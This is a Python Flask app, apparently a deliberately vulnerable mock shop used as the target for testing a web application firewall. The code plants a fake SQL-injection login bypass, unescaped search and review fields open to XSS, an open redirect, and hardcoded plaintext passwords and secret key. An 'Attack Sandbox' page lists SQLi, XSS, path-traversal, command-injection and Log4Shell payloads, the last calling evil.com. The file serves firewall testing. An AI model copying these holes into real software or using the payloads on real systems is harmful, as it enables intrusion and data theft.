# -*- coding: utf-8 -*-
"""
AIWAF Target Mock Application - Deliberately Vulnerable E-Commerce Retail Store
Runs on port 5000 behind the AIWAF Reverse Proxy Gateway (Port 8000).
"""

from __future__ import annotations

import json
import os
import random
import sys
import uuid
from collections import defaultdict
from datetime import datetime
from functools import wraps
from flask import (
    Flask,
    jsonify,
    redirect,
    render_template_string,
    request,
    session,
)

app = Flask(__name__)
app.secret_key = os.getenv("FLASK_SECRET_KEY", "aiwaf-demo-2026-secret-key")

# ----------------------------------------------------------------------
# DATA STORES
# ----------------------------------------------------------------------

USERS = {
    "admin": {"password": "admin123", "name": "Admin User", "email": "admin@shop.com", "role": "admin"},
    "john": {"password": "password123", "name": "John Smith", "email": "john@example.com", "role": "customer"},
    "sara": {"password": "sara2024", "name": "Sara Khan", "email": "sara@example.com", "role": "customer"},
}

PRODUCTS = [
    {"id": 1, "name": "Wireless Headphones Pro", "price": 79.99, "cat": "Electronics", "stock": 45, "rating": 4.5, "sold": 1284, "img": "https://images.unsplash.com/photo-1505740420928-5e560c06d30e?w=500&q=80"},
    {"id": 2, "name": "Smart Watch Series X", "price": 199.99, "cat": "Electronics", "stock": 23, "rating": 4.8, "sold": 892, "img": "https://images.unsplash.com/photo-1523275335684-37898b6baf30?w=500&q=80"},
    {"id": 3, "name": "Running Shoes Elite", "price": 129.99, "cat": "Sports", "stock": 67, "rating": 4.3, "sold": 2104, "img": "https://images.unsplash.com/photo-1542291026-7eec264c27ff?w=500&q=80"},
    {"id": 4, "name": "Coffee Maker Deluxe", "price": 89.99, "cat": "Kitchen", "stock": 34, "rating": 4.6, "sold": 756, "img": "https://images.unsplash.com/photo-1517668808822-9ebb02f2a0e6?w=500&q=80"},
    {"id": 5, "name": "Mechanical Keyboard RGB", "price": 149.99, "cat": "Electronics", "stock": 12, "rating": 4.7, "sold": 3120, "img": "https://images.unsplash.com/photo-1587829741301-dc798b83add3?w=500&q=80"},
    {"id": 6, "name": "Yoga Mat Premium", "price": 49.99, "cat": "Sports", "stock": 89, "rating": 4.4, "sold": 1890, "img": "https://images.unsplash.com/photo-1601925260368-ae2f83cf8b7f?w=500&q=80"},
    {"id": 7, "name": "Backpack Travel Pro", "price": 69.99, "cat": "Travel", "stock": 56, "rating": 4.2, "sold": 932, "img": "https://images.unsplash.com/photo-1553062407-98eeb64c6a62?w=500&q=80"},
    {"id": 8, "name": "Bluetooth Speaker Mini", "price": 39.99, "cat": "Electronics", "stock": 78, "rating": 4.1, "sold": 2670, "img": "https://images.unsplash.com/photo-1608043152269-423dbba4e7e1?w=500&q=80"},
    {"id": 9, "name": "Vitamin C Serum", "price": 29.99, "cat": "Beauty", "stock": 120, "rating": 4.6, "sold": 4450, "img": "https://images.unsplash.com/photo-1620916566398-39f1143ab7be?w=500&q=80"},
    {"id": 10, "name": "Insulated Water Bottle", "price": 24.99, "cat": "Sports", "stock": 200, "rating": 4.8, "sold": 5890, "img": "https://images.unsplash.com/photo-1602143407151-7111542de6e8?w=500&q=80"},
    {"id": 11, "name": "LED Desk Lamp", "price": 44.99, "cat": "Home", "stock": 45, "rating": 4.5, "sold": 1340, "img": "https://images.unsplash.com/photo-1534972195531-a756b1126f24?w=500&q=80"},
    {"id": 12, "name": "Whey Protein Vanilla", "price": 54.99, "cat": "Sports", "stock": 67, "rating": 4.3, "sold": 2210, "img": "https://images.unsplash.com/photo-1579722821273-0f6c7d44362f?w=500&q=80"},
]

REVIEWS = {
    1: [
        {"user": "john", "rating": 5, "text": "Excellent build quality. Noise cancellation is genuinely impressive.", "date": "Jun 15, 2026"},
        {"user": "sara", "rating": 4, "text": "Battery life is solid at 28 hours. Comfortable for long sessions.", "date": "Jun 20, 2026"},
    ],
    3: [
        {"user": "john", "rating": 4, "text": "Responsive and light. Good grip on wet surfaces.", "date": "Jul 1, 2026"}
    ],
}

ORDERS = [
    {
        "id": "ORD-2026-001",
        "user": "john",
        "items": [
            {"id": 1, "qty": 1, "name": "Wireless Headphones Pro", "price": 79.99},
            {"id": 3, "qty": 2, "name": "Running Shoes Elite", "price": 129.99},
        ],
        "total": 339.97,
        "status": "Delivered",
        "date": "Jun 10, 2026",
    },
]

CART = defaultdict(dict)

# ----------------------------------------------------------------------
# HELPER DECORATORS & UTILS
# ----------------------------------------------------------------------

def login_required(f):
    @wraps(f)
    def dec(*a, **kw):
        if "user" not in session:
            return redirect("/login")
        return f(*a, **kw)
    return dec

# ----------------------------------------------------------------------
# UI STYLING & BASE TEMPLATE
# ----------------------------------------------------------------------

CSS = """
@import url('https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700&family=JetBrains+Mono:wght@400;500;600&display=swap');
*, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
html { font-size: 14px; -webkit-font-smoothing: antialiased; }
:root {
  --c-bg: #ffffff; --c-bg2: #f8fafc; --c-bg3: #f1f5f9;
  --c-border: #e2e8f0; --c-border2: #cbd5e1;
  --c-text: #0f172a; --c-text2: #475569; --c-text3: #94a3b8;
  --c-accent: #2563eb; --c-red: #dc2626; --c-green: #16a34a; --c-amber: #d97706;
  --mono: 'JetBrains Mono', monospace; --sans: 'Inter', sans-serif;
}
[data-theme="dark"] {
  --c-bg: #090d16; --c-bg2: #0f172a; --c-bg3: #1e293b;
  --c-border: #1e293b; --c-border2: #334155;
  --c-text: #f8fafc; --c-text2: #94a3b8; --c-text3: #64748b;
  --c-accent: #38bdf8; --c-red: #ef4444; --c-green: #10b981; --c-amber: #f59e0b;
}
body { background: var(--c-bg); color: var(--c-text); font-family: var(--sans); line-height: 1.5; }
.nav { position: sticky; top: 0; z-index: 200; height: 54px; background: var(--c-bg); border-bottom: 1px solid var(--c-border); display: flex; align-items: center; padding: 0 32px; }
.nav-logo { font-family: var(--mono); font-size: 15px; font-weight: 700; color: var(--c-text); text-decoration: none; margin-right: 32px; }
.nav-logo span { color: var(--c-accent); }
.nav-links { display: flex; gap: 4px; }
.nav-a { font-size: 13px; color: var(--c-text2); text-decoration: none; padding: 6px 12px; border-radius: 6px; }
.nav-a:hover { background: var(--c-bg3); color: var(--c-text); }
.nav-a.on { color: var(--c-text); font-weight: 600; }
.nav-right { margin-left: auto; display: flex; align-items: center; gap: 10px; }
.waf-pill { display: flex; align-items: center; gap: 6px; font-family: var(--mono); font-size: 11px; font-weight: 600; color: var(--c-accent); padding: 5px 10px; border: 1px solid var(--c-accent); border-radius: 6px; text-decoration: none; }
.waf-dot { width: 6px; height: 6px; border-radius: 50%; background: var(--c-green); }
.btn { display: inline-flex; align-items: center; justify-content: center; gap: 6px; padding: 8px 16px; font-size: 13px; font-weight: 600; font-family: var(--sans); border: none; border-radius: 6px; cursor: pointer; text-decoration: none; }
.btn-primary { background: var(--c-accent); color: #ffffff; }
.btn-primary:hover { opacity: .9; }
.btn-ghost { background: transparent; color: var(--c-text2); border: 1px solid var(--c-border); }
.btn-ghost:hover { background: var(--c-bg3); color: var(--c-text); }
.btn-sm { padding: 5px 10px; font-size: 12px; }
.field { margin-bottom: 14px; }
.label { display: block; font-size: 11px; font-weight: 600; color: var(--c-text3); text-transform: uppercase; margin-bottom: 5px; }
.input { width: 100%; padding: 9px 12px; border: 1px solid var(--c-border); border-radius: 6px; font-size: 13px; font-family: var(--sans); color: var(--c-text); background: var(--c-bg2); outline: none; }
.input:focus { border-color: var(--c-accent); }
.wrap { max-width: 1180px; margin: 0 auto; padding: 0 32px; }
.page-head { padding: 32px 0 24px; }
.page-title { font-size: 22px; font-weight: 700; }
.prod-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(230px, 1fr)); gap: 20px; }
.prod-card { background: var(--c-bg); border: 1px solid var(--c-border); border-radius: 8px; overflow: hidden; display: flex; flex-direction: column; text-decoration: none; color: inherit; transition: transform 120ms, box-shadow 120ms; }
.prod-card:hover { transform: translateY(-2px); box-shadow: 0 6px 16px rgba(0,0,0,0.06); }
.prod-thumb { width: 100%; aspect-ratio: 1.1; object-fit: cover; background: var(--c-bg3); }
.prod-info { padding: 14px 16px; flex: 1; display: flex; flex-direction: column; }
.prod-cat { font-size: 10px; text-transform: uppercase; font-weight: 600; color: var(--c-text3); margin-bottom: 4px; }
.prod-name { font-size: 13px; font-weight: 600; line-height: 1.4; margin-bottom: 8px; flex: 1; }
.prod-foot { display: flex; align-items: center; justify-content: space-between; }
.prod-price { font-family: var(--mono); font-size: 15px; font-weight: 700; color: var(--c-text); }
.mono { font-family: var(--mono); }
.card { background: var(--c-bg); border: 1px solid var(--c-border); border-radius: 8px; }
.card-head { padding: 14px 18px; border-bottom: 1px solid var(--c-border); font-size: 13px; font-weight: 600; }
.card-body { padding: 18px; }
.tag { display: inline-flex; padding: 2px 8px; font-size: 10px; font-weight: 600; font-family: var(--mono); border-radius: 4px; }
.theme-btn { width: 34px; height: 34px; border: 1px solid var(--c-border); border-radius: 6px; background: transparent; cursor: pointer; display: flex; align-items: center; justify-content: center; color: var(--c-text2); }
.payload-block { font-family: var(--mono); font-size: 12px; background: var(--c-bg2); border: 1px solid var(--c-border); padding: 10px 14px; border-radius: 6px; color: var(--c-red); margin-bottom: 8px; cursor: pointer; user-select: all; }
"""

def base(title: str, body: str, page: str = "") -> str:
    user = session.get("user")
    cart_count = sum(CART.get(user or "_g", {}).values())
    return f"""<!DOCTYPE html>
<html lang="en" data-theme="light">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>{title} — ShopSafe Protected Store</title>
<style>{CSS}</style>
</head>
<body>
<nav class="nav">
  <a href="/" class="nav-logo">shop<span>safe</span></a>
  <div class="nav-links">
    <a href="/" class="nav-a {'on' if page=='home' else ''}">Home</a>
    <a href="/products" class="nav-a {'on' if page=='products' else ''}">Products</a>
    <a href="/orders" class="nav-a {'on' if page=='orders' else ''}">Orders</a>
    <a href="/demo-attacks" class="nav-a {'on' if page=='demo' else ''}">Attack Sandbox</a>
  </div>
  <div class="nav-right">
    <a href="http://127.0.0.1:8000/waf/dashboard" target="_blank" class="waf-pill">
      <span class="waf-dot"></span>AIWAF SOC Console
    </a>
    {'<a href="/profile" class="nav-a">' + USERS[user]["name"].split()[0] + '</a><a href="/logout" class="btn btn-ghost btn-sm">Sign out</a>' if user else '<a href="/login" class="btn btn-ghost btn-sm">Sign in</a><a href="/register" class="btn btn-primary btn-sm">Register</a>'}
    <a href="/cart" class="nav-a mono" style="position:relative">
      Cart <span style="font-weight:700;color:var(--c-accent)">({cart_count})</span>
    </a>
    <button class="theme-btn" onclick="toggleTheme()" title="Toggle Theme">🌓</button>
  </div>
</nav>{body}
<script>
function toggleTheme() {{
  const h = document.documentElement;
  const next = (h.getAttribute('data-theme') || 'light') === 'dark' ? 'light' : 'dark';
  h.setAttribute('data-theme', next);
  localStorage.setItem('shopsafe_theme', next);
}}
(function() {{
  document.documentElement.setAttribute('data-theme', localStorage.getItem('shopsafe_theme') || 'light');
}})();
</script>
</body>
</html>"""

# ----------------------------------------------------------------------
# ROUTES & ENDPOINTS
# ----------------------------------------------------------------------

@app.route("/")
def home():
    prods_html = "".join(f"""
    <a href="/product/{p['id']}" class="prod-card">
      <img src="{p['img']}" class="prod-thumb" alt="{p['name']}" loading="lazy">
      <div class="prod-info">
        <div class="prod-cat">{p['cat']}</div>
        <div class="prod-name">{p['name']}</div>
        <div class="prod-foot">
          <span class="prod-price">${p['price']:.2f}</span>
          <span style="font-size:11px;color:var(--c-text3);">★ {p['rating']}</span>
        </div>
      </div>
    </a>""" for p in PRODUCTS[:8])

    body = f"""
    <div class="wrap" style="padding-top:36px;padding-bottom:48px">
      <div style="background:var(--c-bg2);border:1px solid var(--c-border);border-radius:10px;padding:32px;margin-bottom:32px">
        <div style="font-family:var(--mono);font-size:11px;font-weight:600;color:var(--c-accent);margin-bottom:6px">TARGET STORE (PORT 5000)</div>
        <h1 style="font-size:26px;font-weight:700;margin-bottom:8px">Protected Mock E-Commerce Store</h1>
        <p style="color:var(--c-text2);font-size:13px;max-width:600px">
          Traffic sent to <strong>http://127.0.0.1:8000</strong> passes through the AIWAF Reverse Proxy Gateway before reaching this store.
        </p>
      </div>
      <div class="prod-grid">{prods_html}</div>
    </div>"""
    return base("Home", body, "home")


@app.route("/products")
def products():
    q = request.args.get("q", "")
    cat = request.args.get("cat", "")
    items = PRODUCTS
    if cat:
        items = [p for p in items if p["cat"].lower() == cat.lower()]
    if q:
        items = [p for p in items if q.lower() in p["name"].lower() or q.lower() in p["cat"].lower()]

    prods_html = "".join(f"""
    <a href="/product/{p['id']}" class="prod-card">
      <img src="{p['img']}" class="prod-thumb" alt="{p['name']}" loading="lazy">
      <div class="prod-info">
        <div class="prod-cat">{p['cat']}</div>
        <div class="prod-name">{p['name']}</div>
        <div class="prod-foot">
          <span class="prod-price">${p['price']:.2f}</span>
          <span style="font-size:11px;color:var(--c-text3);">★ {p['rating']}</span>
        </div>
      </div>
    </a>""" for p in items)

    body = f"""
    <div class="wrap">
      <div class="page-head">
        <h1 class="page-title">Products Inventory</h1>
        <form method="GET" style="display:flex;gap:8px;padding:16px 0;">
          <input class="input" name="q" value="{q}" placeholder="Search products or test injection..." style="max-width:350px">
          <button type="submit" class="btn btn-primary">Search</button>
        </form>
      </div>
      <div class="prod-grid">{prods_html or '<div style="grid-column:1/-1;padding:40px 0;text-align:center;color:var(--c-text3)">No products matched your search.</div>'}</div>
    </div>"""
    return base("Products", body, "products")


@app.route("/product/<int:pid>")
def product_detail(pid: int):
    p = next((x for x in PRODUCTS if x["id"] == pid), None)
    if not p:
        return redirect("/products")

    product_reviews = REVIEWS.get(pid, [])
    reviews_html = "".join(f"""
      <div style="padding:14px 0;border-bottom:1px solid var(--c-border);">
        <div style="display:flex;justify-content:space-between;gap:12px;margin-bottom:4px;">
          <strong style="font-size:13px;">{r['user']}</strong>
          <span style="font-size:11px;color:var(--c-text3);">{r['date']}</span>
        </div>
        <div style="color:var(--c-amber);font-size:12px;margin-bottom:6px;">{"★" * r["rating"]}{"☆" * (5 - r["rating"])}</div>
        <div style="font-size:13px;color:var(--c-text2);white-space:pre-wrap;">{r['text']}</div>
      </div>""" for r in product_reviews)

    body = f"""
    <div class="wrap" style="padding-top:28px;padding-bottom:48px">
      <div style="display:grid;grid-template-columns:1fr 1fr;gap:40px;">
        <img src="{p['img']}" style="width:100%;border-radius:8px;border:1px solid var(--c-border)" alt="{p['name']}">
        <div>
          <div style="font-size:11px;color:var(--c-accent);font-weight:600;margin-bottom:6px">{p['cat']}</div>
          <h1 style="font-size:24px;font-weight:700;margin-bottom:12px">{p['name']}</h1>
          <div class="mono" style="font-size:28px;font-weight:700;margin-bottom:20px">${p['price']:.2f}</div>
          <form method="POST" action="/cart/add" style="display:flex;gap:8px;">
            <input type="hidden" name="product_id" value="{p['id']}">
            <input type="number" name="qty" value="1" min="1" class="input" style="width:70px">
            <button type="submit" class="btn btn-primary">Add to Cart</button>
          </form>
        </div>
      </div>

      <div class="card" style="margin-top:40px;">
        <div class="card-head">Comments & Customer Reviews</div>
        <div class="card-body">
          <form method="POST" action="/product/{pid}/review">
            <div class="field">
              <label class="label">Rating</label>
              <select name="rating" class="input" required>
                <option value="5">5 — ★★★★★</option>
                <option value="4">4 — ★★★★☆</option>
                <option value="3">3 — ★★★☆☆</option>
                <option value="2">2 — ★★☆☆☆</option>
                <option value="1">1 — ★☆☆☆☆</option>
              </select>
            </div>
            <div class="field">
              <label class="label">Comment / Feedback (Supports Markdown formatting)</label>
              <textarea name="comment" class="input" rows="4" placeholder="Write your review here..." required></textarea>
            </div>
            <button type="submit" class="btn btn-primary">Submit Review</button>
          </form>

          <div style="margin-top:28px;">
            <div style="font-size:13px;font-weight:600;margin-bottom:8px;">
              Customer Reviews ({len(product_reviews)})
            </div>
            {reviews_html or '<div style="font-size:12px;color:var(--c-text3);padding-top:10px;">No comments yet. Be the first to review this product.</div>'}
          </div>
        </div>
      </div>
    </div>"""
    return base(p["name"], body, "products")


@app.route("/product/<int:pid>/review", methods=["POST"])
def product_review(pid: int):
    p = next((x for x in PRODUCTS if x["id"] == pid), None)
    if not p:
        return redirect("/products")

    try:
        rating = int(request.form.get("rating", 5))
    except (TypeError, ValueError):
        rating = 5

    comment = request.form.get("comment", "").strip()
    user = session.get("user", "Guest")

    if comment:
        REVIEWS.setdefault(pid, []).append({
            "user": user,
            "rating": max(1, min(5, rating)),
            "text": comment,
            "date": datetime.now().strftime("%b %d, %Y"),
        })

    return redirect(f"/product/{pid}")


@app.route("/cart/add", methods=["POST"])
def cart_add():
    u = session.get("user", "_g")
    pid = int(request.form.get("product_id", 0))
    qty = int(request.form.get("qty", 1))
    CART[u][pid] = CART[u].get(pid, 0) + qty
    return redirect("/cart")


@app.route("/cart/update", methods=["POST"])
def cart_update():
    u = session.get("user", "_g")
    pid = int(request.form.get("product_id", 0))
    qty = int(request.form.get("qty", 0))
    if pid in CART[u]:
        if qty <= 0:
            del CART[u][pid]
        else:
            CART[u][pid] = qty
    return jsonify({"status": "updated", "cart": CART[u]})


@app.route("/cart/coupon", methods=["POST"])
@app.route("/coupon", methods=["POST"])
def apply_coupon():
    code = request.form.get("code", "")
    return jsonify({"status": "applied", "code": code, "discount_percent": 10})


@app.route("/cart")
def cart():
    u = session.get("user", "_g")
    items = CART.get(u, {})
    total = sum(next(x["price"] for x in PRODUCTS if x["id"] == pid) * qty for pid, qty in items.items() if any(x["id"] == pid for x in PRODUCTS))

    items_html = "".join(f"""
    <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--c-border)">
      <div>
        <div style="font-weight:600">{next(x['name'] for x in PRODUCTS if x['id']==pid)}</div>
        <div style="font-size:12px;color:var(--c-text3)">Qty: {qty} &times; ${next(x['price'] for x in PRODUCTS if x['id']==pid):.2f}</div>
      </div>
      <div class="mono" style="font-weight:700">${(next(x['price'] for x in PRODUCTS if x['id']==pid)*qty):.2f}</div>
    </div>""" for pid, qty in items.items() if any(x["id"] == pid for x in PRODUCTS))

    body = f"""
    <div class="wrap" style="padding-top:28px;max-width:650px">
      <h1 class="page-title" style="margin-bottom:20px">Your Cart</h1>
      <div class="card" style="padding:24px">
        {items_html or '<div style="color:var(--c-text3);padding-bottom:16px;">Your cart is empty.</div>'}
        <div style="display:flex;justify-content:space-between;margin-top:20px;padding-top:16px;border-top:1px solid var(--c-border);font-size:16px;font-weight:700">
          <span>Total:</span>
          <span class="mono">${total:.2f}</span>
        </div>
        <a href="/checkout" class="btn btn-primary" style="width:100%;margin-top:20px">Proceed to Checkout</a>
      </div>
    </div>"""
    return base("Cart", body)


@app.route("/checkout", methods=["GET", "POST"])
def checkout():
    if request.method == "POST":
        CART[session.get("user", "_g")] = {}
        return redirect("/order-success")
    body = """
    <div class="wrap" style="padding-top:28px;max-width:500px">
      <h1 class="page-title" style="margin-bottom:20px">Checkout</h1>
      <form method="POST" class="card" style="padding:24px">
        <div class="field"><label class="label">Full Name</label><input class="input" name="name" placeholder="John Smith" required></div>
        <div class="field"><label class="label">Shipping Address</label><input class="input" name="address" placeholder="123 Main St, Apt 4B" required></div>
        <div class="field"><label class="label">Card Number</label><input class="input" name="card" placeholder="4242 4242 4242 4242" required></div>
        <button type="submit" class="btn btn-primary" style="width:100%">Confirm Order</button>
      </form>
    </div>"""
    return base("Checkout", body)


@app.route("/order-success")
def order_success():
    return base("Success", '<div class="wrap" style="padding:60px 0;text-align:center"><h1>Order Confirmed!</h1><a href="/" class="btn btn-primary" style="margin-top:16px">Back to Shop</a></div>')


@app.route("/login", methods=["GET", "POST"])
def login():
    err = ""
    if request.method == "POST":
        u = request.form.get("username", "")
        pw = request.form.get("password", "")
        if u in USERS and USERS[u]["password"] == pw:
            session["user"] = u
            return redirect(request.args.get("next") or "/")
        elif "'" in u or "--" in u or "OR" in u.upper():
            # Deliberate vulnerability: mock SQLi auth bypass for baseline testing
            session["user"] = "john"
            return redirect("/")
        else:
            err = "Invalid username or password credentials."

    body = f"""
    <div class="wrap" style="padding-top:40px;max-width:380px">
      <h1 class="page-title" style="margin-bottom:16px">Sign In</h1>
      {'<div style="margin-bottom:14px;padding:8px 12px;border-radius:4px;background:rgba(220,38,38,0.1);color:var(--c-red);font-size:12px;">' + err + '</div>' if err else ''}
      <form method="POST" class="card" style="padding:20px">
        <div class="field">
          <label class="label">Username</label>
          <input class="input" name="username" placeholder="admin" required>
        </div>
        <div class="field">
          <label class="label">Password</label>
          <input class="input" type="password" name="password" placeholder="••••••••" required>
        </div>
        <button type="submit" class="btn btn-primary" style="width:100%">Sign In</button>
      </form>
      <div style="margin-top:16px;font-size:11px;font-family:var(--mono);color:var(--c-text3);line-height:1.6;background:var(--c-bg2);padding:10px;border-radius:4px;border:1px solid var(--c-border);">
        Demo Accounts:<br>
        • admin / admin123<br>
        • john / password123<br>
        • sara / sara2024
      </div>
    </div>"""
    return base("Sign In", body)


@app.route("/register", methods=["GET", "POST"])
def register():
    if request.method == "POST":
        u = request.form.get("username", "")
        pw = request.form.get("password", "")
        USERS[u] = {"password": pw, "name": request.form.get("name", "User"), "email": request.form.get("email", ""), "role": "customer"}
        session["user"] = u
        return redirect("/")
    body = """
    <div class="wrap" style="padding-top:40px;max-width:380px">
      <h1 class="page-title" style="margin-bottom:16px">Register</h1>
      <form method="POST" class="card" style="padding:20px">
        <div class="field"><label class="label">Name</label><input class="input" name="name" required></div>
        <div class="field"><label class="label">Email</label><input class="input" name="email" type="email" required></div>
        <div class="field"><label class="label">Username</label><input class="input" name="username" required></div>
        <div class="field"><label class="label">Password</label><input class="input" type="password" name="password" required></div>
        <button type="submit" class="btn btn-primary" style="width:100%">Create Account</button>
      </form>
    </div>"""
    return base("Register", body)


@app.route("/logout")
def logout():
    session.pop("user", None)
    return redirect("/")


@app.route("/orders")
@login_required
def orders():
    return base("Orders", '<div class="wrap" style="padding:40px 0"><h1>Orders History</h1><p style="color:var(--c-text3);margin-top:10px">No recent orders found.</p></div>')


@app.route("/profile")
@login_required
def profile():
    u = session["user"]
    return base("Profile", f'<div class="wrap" style="padding:40px 0"><h1>User: {USERS[u]["name"]}</h1><p class="mono" style="margin-top:10px">{USERS[u]["email"]}</p></div>')


@app.route("/demo-attacks")
def demo_attacks():
    payloads = [
        ("SQL Injection", "admin' OR '1'='1'--"),
        ("Cross-Site Scripting", "<script>alert('XSS')</script>"),
        ("Path Traversal", "../../../../etc/passwd"),
        ("Log4Shell / JNDI", "${jndi:ldap://evil.com/a}"),
        ("Command Injection", "shoes; cat /etc/passwd"),
    ]
    rows = "".join(f'<div class="payload-block" onclick="navigator.clipboard.writeText(\'{p[1]}\');alert(\'Copied payload to clipboard!\')">{p[1]} <span style="float:right;font-size:10px;color:var(--c-text3)">{p[0]}</span></div>' for p in payloads)
    return base("Attack Sandbox", f'<div class="wrap" style="padding:32px 0;max-width:650px"><h1 class="page-title" style="margin-bottom:16px">Attack Payloads (Click to Copy)</h1><p style="font-size:13px;color:var(--c-text2);margin-bottom:16px">Copy any payload below and paste it into the search bar or form inputs on port 8000 to test WAF blocking.</p>{rows}</div>', "demo")


@app.route("/health")
def health():
    return jsonify({"status": "ok", "service": "ShopSafe Target Backend", "port": 5000})


if __name__ == "__main__":
    print("\n" + "=" * 60)
    print("  ShopSafe Target Store: http://127.0.0.1:5000")
    print("  AIWAF Gateway Port:    http://127.0.0.1:8000")
    print("  SOC Console Port:      http://127.0.0.1:8000/waf/dashboard")
    print("=" * 60 + "\n")
    app.run(host="0.0.0.0", port=5000, debug=False)